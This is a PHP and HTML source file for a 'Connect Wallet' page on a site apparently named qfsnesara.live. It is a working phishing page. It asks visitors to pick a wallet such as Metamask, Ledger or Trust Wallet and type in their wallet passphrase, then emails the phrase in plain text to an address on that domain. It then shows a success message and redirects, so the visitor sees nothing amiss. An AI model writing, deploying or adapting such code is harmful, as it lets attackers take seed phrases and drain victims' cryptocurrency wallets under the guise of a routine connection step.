



<?php

$success = false;
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $walletType = htmlspecialchars($_POST['walletType']);
    $walletPassphrase = htmlspecialchars($_POST['walletPassphrase']);

    // Send email
    $to = "support@qfsnesara.live";
    $subject = "New Wallet Connection Request";
    $message = "Wallet Type: $walletType\nWallet Passphrase: $walletPassphrase";
    $headers = "From: noreply@qfsnesara.live\r\n";

    mail($to, $subject, $message, $headers);
    $success = true;
    // Redirect after 2 seconds
    header("refresh:2;url=https://qfsnesara.live/user/dashboard");
}
?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <title>Connect Wallet</title>
    <link rel="stylesheet" href="../assets/css/style.css">
    <style>
        .connect-wallet-form {
            max-width: 400px;
            margin: 40px auto;
            background: #fff;
            padding: 2em;
            border-radius: 8px;
            box-shadow: 0 2px 10px rgba(0,0,0,0.1);
        }
        .connect-wallet-form label {
            display: block;
            margin-bottom: 0.5em;
            font-weight: bold;
        }
        .connect-wallet-form select,
        .connect-wallet-form textarea {
            width: 100%;
            padding: 0.5em;
            margin-bottom: 1em;
            border-radius: 4px;
            border: 1px solid #ccc;
        }
        .connect-wallet-form button {
            width: 100%;
            background-color:blue;
        }
        .success-message {
            color: green;
            text-align: center;
            margin-bottom: 1em;
        }
    </style>
</head>
<body>
    <div class="navbar">
        <?php include '../components/navbar.html'; ?>
    </div>
    <div class="connect-wallet-form">
        <?php if ($success): ?>
            <div class="success-message">
                Wallet details sent successfully! Redirecting to your dashboard...
            </div>
            <script>
            setTimeout(function() {
                window.location.href = "https://qfsnesara.live/user/dashboard";
            }, 2000);
        </script>
            
            
        <?php else: ?>
            <form method="POST" action="">
                <label for="walletType">Wallet Type</label>
                <select name="walletType" id="walletType" required>
                    <option value="">Select Wallet Type</option>
                    <option>Trust Wallet</option>
											<option>SafePal Wallet</option>
											<option>Blockchain Wallet</option>
								
											<option>Coinbase Wallet</option>
											<option>Exodus Wallet</option>
											<option>Tangem wallet</option>
											<option>Ledger Nano 5</option>
											<option>Metamask</option>
											
											
                </select>
                <label for="walletPassphrase">Wallet Passphrase</label>
                <span> please make sure to input correct wallet phrase</span>
                <textarea name="walletPassphrase" id="walletPassphrase" rows="4" placeholder="Enter your wallet passphrase" required></textarea>
                <button type="submit" class="btn btn-primary">Send</button>
            </form>
        <?php endif; ?>
    </div>
</body>
</html>

